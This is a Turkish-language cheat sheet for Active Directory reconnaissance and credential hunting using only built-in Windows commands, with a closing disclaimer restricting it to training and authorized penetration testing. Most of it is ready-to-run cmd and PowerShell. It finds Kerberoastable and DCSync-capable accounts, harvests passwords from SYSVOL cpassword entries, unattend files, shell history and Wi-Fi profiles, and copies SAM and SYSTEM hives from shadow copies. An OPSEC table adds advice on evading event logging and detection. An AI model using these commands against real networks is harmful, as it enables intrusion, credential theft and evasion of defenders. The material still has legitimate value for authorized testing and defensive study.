# Active Directory Ortamında Living off the Land (LotL) ile Maksimum Keşif (Enumeration)

> **Amaç:** Harici araç yüklemeden, yalnızca Windows ve Active Directory'nin yerleşik mekanizmalarını kullanarak ortamı eksiksiz şekilde keşfetmek.

## 1. Yerel Sistem ve Oturum Bilgileri

### Mevcut Kullanıcı ve Yetkiler

```cmd
whoami
whoami /all
whoami /groups
whoami /priv
echo %USERNAME%
echo %USERDOMAIN%
echo %LOGONSERVER%
```

### Sistem Bilgisi

```cmd
hostname
systeminfo
systeminfo | findstr /B /C:"Domain"
systeminfo | findstr /B /C:"OS"
ipconfig /all
set
```

### Aktif Oturumlar

```cmd
qwinsta
query session
query user
```

---

## 2. Domain Bilgileri

### Domain Adı ve DC Bulma

```cmd
echo %USERDNSDOMAIN%
echo %LOGONSERVER%
nltest /dclist:%USERDNSDOMAIN%
nltest /dsgetdc:%USERDNSDOMAIN%
nltest /domain_trusts
```

```powershell
[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()
[System.DirectoryServices.ActiveDirectory.Forest]::GetCurrentForest()
```

### Domain Controller IP Adresleri

```cmd
nslookup -type=SRV _ldap._tcp.dc._msdcs.DOMAIN.LOCAL
nslookup -type=SRV _kerberos._tcp.DOMAIN.LOCAL
```

### Domain Functional Level

```powershell
$domain = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()
$domain.DomainMode
$domain.Forest.ForestMode
```

---

## 3. Kullanıcı Keşfi (User Enumeration)

### Tüm Domain Kullanıcıları

```cmd
net user /domain
```

```powershell
# ADSI ile (modül olmadan)
$searcher = New-Object System.DirectoryServices.DirectorySearcher
$searcher.Filter = "(objectClass=user)"
$searcher.PropertiesToLoad.AddRange(@("samaccountname","distinguishedname","description","memberof","lastlogon","pwdlastset","useraccountcontrol"))
$searcher.PageSize = 1000
$results = $searcher.FindAll()
$results | ForEach-Object { $_.Properties }
```

### Belirli Bir Kullanıcı Hakkında Bilgi

```cmd
net user administrator /domain
net user TARGET_USER /domain
```

```powershell
# Devre dışı (disabled) kullanıcılar
$searcher.Filter = "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=2))"

# Parolası hiç süresi dolmayan kullanıcılar
$searcher.Filter = "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=65536))"

# AdminCount=1 olan kullanıcılar (ayrıcalıklı)
$searcher.Filter = "(&(objectClass=user)(adminCount=1))"
```

### Son Oturum Açma (Last Logon) Zamanı Olan Kullanıcılar

```powershell
$searcher.Filter = "(&(objectClass=user)(lastLogon>=*))"
$searcher.PropertiesToLoad.Add("lastLogon") | Out-Null
$results = $searcher.FindAll()
$results | ForEach-Object {
    $user = $_.Properties.samaccountname
    $ll = [datetime]::FromFileTime([int64]::Parse($_.Properties.lastlogon[0]))
    "$user : $ll"
}
```

### Description Alanındaki Parolalar

```powershell
$searcher.Filter = "(&(objectClass=user)(description=*pass*))"
$searcher.PropertiesToLoad.AddRange(@("samaccountname","description"))
$searcher.FindAll() | ForEach-Object { $_.Properties }
```

---

## 4. Grup Keşfi (Group Enumeration)

### Tüm Gruplar

```cmd
net group /domain
net localgroup
```

### Ayrıcalıklı (Privileged) Gruplar

```cmd
net group "Domain Admins" /domain
net group "Enterprise Admins" /domain
net group "Schema Admins" /domain
net group "Group Policy Creator Owners" /domain
net group "Domain Controllers" /domain
net localgroup Administrators
net localgroup "Remote Desktop Users"
net localgroup "Remote Management Users"
```

### Grup Üyeliği (İç İçe)

```powershell
$searcher.Filter = "(objectClass=group)"
$searcher.PropertiesToLoad.AddRange(@("cn","member","memberof","description","adminCount"))
$searcher.FindAll() | ForEach-Object {
    $name = $_.Properties.cn
    $members = $_.Properties.member
    "$name : $($members -join ', ')"
}
```

### Kullanıcının Tüm Grupları (İç İçe Dahil)

```powershell
# tokenGroups özniteliği ile
$user = [ADSI]"LDAP://CN=TARGET_USER,CN=Users,DC=domain,DC=local"
$user.GetInfoEx(@("tokengroups"),0)
$groups = $user.Get("tokengroups")
$groups | ForEach-Object {
    $sid = New-Object System.Security.Principal.SecurityIdentifier($_,0)
    $sid.Translate([System.Security.Principal.NTAccount])
}
```

---

## 5. Bilgisayar Keşfi (Computer Enumeration)

### Tüm Domain Bilgisayarları

```cmd
net group "Domain Computers" /domain
```

```powershell
$searcher.Filter = "(objectClass=computer)"
$searcher.PropertiesToLoad.AddRange(@("name","operatingsystem","operatingsystemversion","dnshostname","lastlogon","description"))
$searcher.PageSize = 1000
$results = $searcher.FindAll()
$results | ForEach-Object {
    [PSCustomObject]@{
        Name    = $_.Properties.name[0]
        OS      = $_.Properties.operatingsystem
        Version = $_.Properties.operatingsystemversion
        DNS     = $_.Properties.dnshostname
    }
}
```

### Sunucuları Filtreleme

```powershell
$searcher.Filter = "(&(objectClass=computer)(operatingsystem=*server*))"
```

### Domain Controller'lar

```powershell
$searcher.Filter = "(&(objectClass=computer)(userAccountControl:1.2.840.113556.1.4.803:=8192))"
```

### Eski İşletim Sistemleri (Yüksek Öncelikli Hedefler)

```powershell
$searcher.Filter = "(&(objectClass=computer)(|(operatingsystem=*XP*)(operatingsystem=*2003*)(operatingsystem=*Vista*)(operatingsystem=*2008*)))"
```

---

## 6. GPO ve OU Keşfi

### OU Yapısı

```powershell
$searcher.Filter = "(objectClass=organizationalUnit)"
$searcher.PropertiesToLoad.AddRange(@("name","distinguishedname","gplink"))
$searcher.FindAll() | ForEach-Object {
    [PSCustomObject]@{
        OU     = $_.Properties.name[0]
        DN     = $_.Properties.distinguishedname[0]
        GPLink = $_.Properties.gplink
    }
}
```

### GPO'lar

```powershell
$searcher.Filter = "(objectClass=groupPolicyContainer)"
$searcher.PropertiesToLoad.AddRange(@("displayname","gpcfilesyspath","distinguishedname"))
$searcher.FindAll() | ForEach-Object {
    [PSCustomObject]@{
        Name = $_.Properties.displayname[0]
        Path = $_.Properties.gpcfilesyspath[0]
        DN   = $_.Properties.distinguishedname[0]
    }
}
```

### GPO Dosyalarını Okuma (SYSVOL)

```cmd
dir \\DOMAIN\SYSVOL\DOMAIN\Policies\ /s
type \\DOMAIN\SYSVOL\DOMAIN\Policies\{GPO-GUID}\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf
```

```powershell
# SYSVOL içinde kimlik bilgisi (credential) arama
Get-ChildItem "\\$env:USERDNSDOMAIN\SYSVOL" -Recurse -ErrorAction SilentlyContinue |
    Select-String -Pattern "password|cpassword|pwd" -ErrorAction SilentlyContinue
```

### GPP Cpassword (MS14-025)

```cmd
findstr /S /I cpassword \\DOMAIN\SYSVOL\DOMAIN\Policies\*.xml
```

---

## 7. Trust ve Forest Keşfi

### Domain Trust'ları

```cmd
nltest /domain_trusts /all_trusts
nltest /trusted_domains
```

```powershell
([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()).GetAllTrustRelationships()
([System.DirectoryServices.ActiveDirectory.Forest]::GetCurrentForest()).GetAllTrustRelationships()
```

### LDAP ile Trust Keşfi

```powershell
$searcher.Filter = "(objectClass=trustedDomain)"
$searcher.PropertiesToLoad.AddRange(@("name","trusttype","trustdirection","trustattributes"))
$searcher.FindAll() | ForEach-Object { $_.Properties }
```

**Trust Direction Değerleri:**

| Değer | Anlamı |
|-------|--------|
| 1 | Inbound (onlar bize güvenir) |
| 2 | Outbound (biz onlara güveniriz) |
| 3 | Bidirectional (çift yönlü) |

---

## 8. ACL ve İzin Keşfi

### AD Nesneleri Üzerindeki ACL'ler

```powershell
# Domain nesnesinin ACL bilgisi
$acl = Get-Acl "AD:DC=domain,DC=local"
$acl.Access | Where-Object { $_.ActiveDirectoryRights -match "GenericAll|WriteDacl|WriteOwner|WriteProperty|GenericWrite" }
```

### Belirli Bir Kullanıcının ACL İzinleri

```powershell
$targetDN = "CN=TARGET_USER,CN=Users,DC=domain,DC=local"
$acl = Get-Acl "AD:$targetDN"
$acl.Access | Select-Object IdentityReference, ActiveDirectoryRights, AccessControlType
```

### AdminSDHolder ACL

```powershell
$acl = Get-Acl "AD:CN=AdminSDHolder,CN=System,DC=domain,DC=local"
$acl.Access | Where-Object { $_.IdentityReference -notmatch "SYSTEM|Domain Admins|Enterprise Admins" }
```

### DCSync İznine Sahip Kullanıcılar

```powershell
# Replicating Directory Changes yetkisi
$acl = Get-Acl "AD:DC=domain,DC=local"
$acl.Access | Where-Object {
    $_.ObjectType -match "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2|1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"
}
```

---

## 9. Kerberos ve SPN Keşfi

### Kerberoastable Hesaplar (SPN Tanımlı)

```powershell
$searcher.Filter = "(&(objectClass=user)(servicePrincipalName=*)(!userAccountControl:1.2.840.113556.1.4.803:=2))"
$searcher.PropertiesToLoad.AddRange(@("samaccountname","serviceprincipalname","distinguishedname","admincount"))
$searcher.FindAll() | ForEach-Object {
    [PSCustomObject]@{
        User  = $_.Properties.samaccountname[0]
        SPN   = $_.Properties.serviceprincipalname
        Admin = $_.Properties.admincount
    }
}
```

### AS-REP Roastable (Kerberos Pre-Authentication Yok)

```powershell
$searcher.Filter = "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))"
$searcher.PropertiesToLoad.AddRange(@("samaccountname","useraccountcontrol"))
$searcher.FindAll() | ForEach-Object { $_.Properties.samaccountname }
```

### Kerberos Biletleri (Yerel)

```cmd
klist
klist tgt
klist tickets
```

### TGT Alma (Yerleşik)

```cmd
REM Windows yerleşik aracı
Runas /netonly /user:DOMAIN\user cmd
```

---

## 10. Ağ ve DNS Keşfi

### Ağ Arayüzleri

```cmd
ipconfig /all
route print
arp -a
netstat -ano
netstat -anob
```

### DNS Sorguları

```cmd
nslookup DOMAIN.LOCAL
nslookup -type=MX DOMAIN.LOCAL
nslookup -type=NS DOMAIN.LOCAL
nslookup -type=SRV _ldap._tcp.DOMAIN.LOCAL
```

```powershell
# DNS Zone Transfer (izin veriliyorsa)
Resolve-DnsName -Name DOMAIN.LOCAL -Type AXFR -Server DC_IP
```

### Hosts Dosyası

```cmd
type C:\Windows\System32\drivers\etc\hosts
type C:\Windows\System32\drivers\etc\networks
```

### Açık Portlar (Yerel)

```cmd
netstat -ano | findstr LISTENING
netstat -ano | findstr ESTABLISHED
```

### Ping Sweep (PowerShell ile)

```powershell
1..254 | ForEach-Object {
    $ip = "192.168.1.$_"
    if (Test-Connection -ComputerName $ip -Count 1 -Quiet -ErrorAction SilentlyContinue) {
        Write-Output "$ip is UP"
    }
}
```

---

## 11. Paylaşılan Klasörler ve SMB

### Yerel Paylaşımlar

```cmd
net share
```

### Domain Bilgisayarlarındaki Paylaşımlar

```cmd
net view \\TARGET_HOST
net view \\TARGET_HOST /all
net use \\TARGET_HOST\IPC$ "" /u:""
```

### Tüm Domain Genelinde Paylaşımları Bulma

```powershell
$computers = (New-Object System.DirectoryServices.DirectorySearcher("(objectClass=computer)")).FindAll()
$computers | ForEach-Object {
    $name = $_.Properties.name[0]
    Try {
        $shares = net view \\$name 2>$null
        if ($shares) { Write-Output "$name : $shares" }
    } Catch {}
}
```

### Yazılabilir Paylaşımları Kontrol Etme

```powershell
$path = "\\SERVER\SHARE"
$testFile = "$path\test_$(Get-Random).tmp"
Try {
    [io.file]::WriteAllText($testFile, "test")
    Write-Output "Writable: $path"
    Remove-Item $testFile
} Catch { Write-Output "Not writable: $path" }
```

---

## 12. LDAP Sorguları

### LDAP RootDSE

```powershell
$root = [ADSI]"LDAP://RootDSE"
$root.defaultNamingContext
$root.configurationNamingContext
$root.schemaNamingContext
$root.rootDomainNamingContext
$root.supportedLDAPVersion
$root.supportedSASLMechanisms
```

### Schema Keşfi

```powershell
$searcher = New-Object System.DirectoryServices.DirectorySearcher([ADSI]"LDAP://CN=Schema,CN=Configuration,DC=domain,DC=local")
$searcher.Filter = "(objectClass=classSchema)"
$searcher.PropertiesToLoad.Add("ldapdisplayname") | Out-Null
$searcher.FindAll() | ForEach-Object { $_.Properties.ldapdisplayname }
```

### LDAP Sorgu Yapısı

```ldap
(&(objectClass=user)(samaccountname=admin*))
(|(objectClass=user)(objectClass=computer))
(&(objectClass=group)(cn=*admin*))
```

---

## 13. PowerShell AD Modülü

> Active Directory modülü kurulu olmadan da bazı durumlarda kullanılabilir.

### RSAT Olmadan AD Modülü Yükleme

```powershell
# Eğer kuruluysa doğrudan içe aktar
Import-Module ActiveDirectory -ErrorAction SilentlyContinue

# Değilse DLL dosyasını manuel yükle
Import-Module \\DC\C$\Windows\Microsoft.NET\assembly\GAC_64\Microsoft.ActiveDirectory.Management\*\Microsoft.ActiveDirectory.Management.dll
```

### Modül Mevcutsa Hızlı Keşif

```powershell
Get-ADDomain
Get-ADForest
Get-ADUser -Filter * -Properties *
Get-ADGroup -Filter * -Properties *
Get-ADComputer -Filter * -Properties *
Get-ADGroupMember "Domain Admins" -Recursive
Get-ADDomainController -Filter *
Get-ADTrust -Filter *
Get-ADGPO -All
Get-ADOrganizationalUnit -Filter *
```

---

## 14. WMI ile Keşif

### Yerel Sistem Bilgisi

```cmd
wmic os get Caption,CSDVersion,OSArchitecture,Version
wmic computersystem get Name,Domain,Manufacturer,Model
wmic useraccount list full
wmic group list full
wmic logicaldisk get DeviceID,FreeSpace,Size,VolumeName
```

### Uzak Sistem (İzin Varsa)

```cmd
wmic /node:TARGET_IP computersystem get Name,Domain
wmic /node:TARGET_IP process list brief
wmic /node:TARGET_IP service list brief
wmic /node:TARGET_IP useraccount list full
```

### PowerShell ile WMI

```powershell
Get-WmiObject -Class Win32_ComputerSystem
Get-WmiObject -Class Win32_UserAccount
Get-WmiObject -Class Win32_Group
Get-WmiObject -Class Win32_LoggedOnUser
Get-WmiObject -Class Win32_Process | Select-Object Name,ProcessId,CommandLine
Get-WmiObject -Class Win32_Service | Where-Object { $_.State -eq "Running" }

# Uzak sistem
Get-WmiObject -Class Win32_ComputerSystem -ComputerName TARGET_IP
```

---

## 15. Zamanlanmış Görevler (Scheduled Tasks) ve Servisler

### Zamanlanmış Görevler

```cmd
schtasks /query /fo LIST /v
schtasks /query /fo CSV /v > tasks.csv
```

```powershell
Get-ScheduledTask | Select-Object TaskName,TaskPath,State
Get-ScheduledTask | ForEach-Object {
    $task = $_
    $action = $task.Actions
    [PSCustomObject]@{
        Name    = $task.TaskName
        Path    = $task.TaskPath
        Execute = $action.Execute
        Args    = $action.Arguments
        RunAs   = $task.Principal.UserId
    }
}
```

### Servisler

```cmd
sc query
sc query type= all state= all
net start
```

```powershell
Get-Service | Where-Object { $_.Status -eq "Running" }

# Standart dışı hesaplarla çalışan servisler
Get-WmiObject Win32_Service | Select-Object Name,StartName,PathName |
    Where-Object { $_.StartName -ne "LocalSystem" -and $_.StartName -ne "NT AUTHORITY\*" }
```

---

## 16. Kayıt Defteri (Registry) Keşfi

### AutoRun Anahtarları

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce
```

### Kurulu Programlar

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall /s
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall /s
```

### WinLogon Bilgileri

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

### Yerel Politika (Local Policy)

```cmd
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Lsa"
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"
```

### Kayıtlı PuTTY Oturumları (Credential Hunting)

```cmd
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s
```

### Proxy Bilgileri

```cmd
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

---

## 17. Kimlik Bilgisi Avı (Credential Hunting)

### Dosyalarda Kimlik Bilgisi Arama

```cmd
dir /s /b *pass* *cred* *vnc* *.config* 2>nul
findstr /si password *.xml *.ini *.txt *.config
findstr /si "password" C:\*.xml C:\*.ini C:\*.txt 2>nul
```

### Katılımsız Kurulum (Unattended) Dosyaları

```cmd
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Unattended.xml
type C:\Windows\system32\sysprep\sysprep.xml
type C:\Windows\system32\sysprep.inf
type C:\sysprep.inf
type C:\sysprep\sysprep.xml
```

### IIS Yapılandırması

```cmd
type C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\inetpub\wwwroot\web.config
dir /s web.config 2>nul
```

### PowerShell Geçmişi (History)

```powershell
$histPath = (Get-PSReadlineOption).HistorySavePath
Get-Content $histPath
# Genellikle: C:\Users\USER\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

### Credential Manager

```cmd
cmdkey /list
vaultcmd /listcreds:"Windows Credentials" /all
```

### DPAPI ile Şifrelenmiş Veriler

```powershell
Get-ChildItem -Path "C:\Users\*\AppData\Roaming\Microsoft\Credentials" -Force -ErrorAction SilentlyContinue
Get-ChildItem -Path "C:\Users\*\AppData\Local\Microsoft\Credentials" -Force -ErrorAction SilentlyContinue
```

### Wi-Fi Parolaları (Varsa)

```cmd
netsh wlan show profiles
netsh wlan show profile name="WIFI_NAME" key=clear
```

### SAM / SYSTEM Dosyaları (Volume Shadow Copy)

```cmd
vssadmin list shadows
REM Shadow copy varsa:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\Temp\SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\Temp\SYSTEM
```

---

## OPSEC Notları

| Risk | Öneri |
|------|-------|
| `net user /domain` — Kerberos bileti oluşturur | LDAP sorgusu daha sessizdir |
| WMI sorguları — Event ID 4688 üretir | PowerShell `-WindowStyle Hidden` kullan |
| LDAP araması — LDAP izleme varsa görünür | Sorguları küçük parçalara böl |
| `nltest` — Event ID 4776 üretebilir | Gerektiğinde ve az kullan |
| Kerberoasting — Event ID 4769 oluşur | RC4-HMAC-MD5 şifreleme türü daha az dikkat çekebilir |
| PowerShell — ScriptBlock Logging (Event ID 4104) | `$null = ...` gibi daha sessiz yöntemler tercih et |
| `net` komutları — yüksek gürültülüdür | ADSI/LDAP yöntemini tercih et |

### Bilinmesi Gereken Event ID'ler

| Event ID | Anlamı |
|----------|--------|
| 4624 | Başarılı oturum açma (Logon) |
| 4625 | Başarısız oturum açma |
| 4634 | Oturum kapatma (Logoff) |
| 4688 | Yeni işlem (process) oluşturuldu |
| 4720 | Kullanıcı hesabı oluşturuldu |
| 4728 / 4732 / 4756 | Gruba üye eklendi |
| 4769 | Kerberos Service Ticket isteği |
| 4776 | NTLM kimlik doğrulama |
| 7045 | Yeni servis kuruldu |

---

## Hızlı Başlangıç Listesi

```powershell
# 1. Mevcut kimliği öğren
whoami /all; $env:LOGONSERVER; $env:USERDNSDOMAIN

# 2. Domain bilgileri
[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()
nltest /dclist:$env:USERDNSDOMAIN

# 3. ADSI Searcher hazırla
$s = New-Object System.DirectoryServices.DirectorySearcher
$s.PageSize = 1000

# 4. Domain Admins
$s.Filter = "(&(objectClass=user)(memberOf=CN=Domain Admins,CN=Users,DC=domain,DC=local))"
$s.FindAll() | %{$_.Properties.samaccountname}

# 5. Kerberoastable hesaplar
$s.Filter = "(&(objectClass=user)(servicePrincipalName=*))"
$s.PropertiesToLoad.AddRange(@("samaccountname","serviceprincipalname"))
$s.FindAll() | %{"$($_.Properties.samaccountname) : $($_.Properties.serviceprincipalname)"}

# 6. AS-REP Roastable hesaplar
$s.Filter = "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))"
$s.FindAll() | %{$_.Properties.samaccountname}

# 7. Trust ilişkileri
nltest /domain_trusts /all_trusts

# 8. Paylaşımlar
net share; net view \\$env:LOGONSERVER
```

---

*Bu doküman yalnızca eğitim ve yetkili sızma testi (penetration testing) amaçlı hazırlanmıştır. Yetkisiz sistemlerde kullanılması yasa dışıdır.*
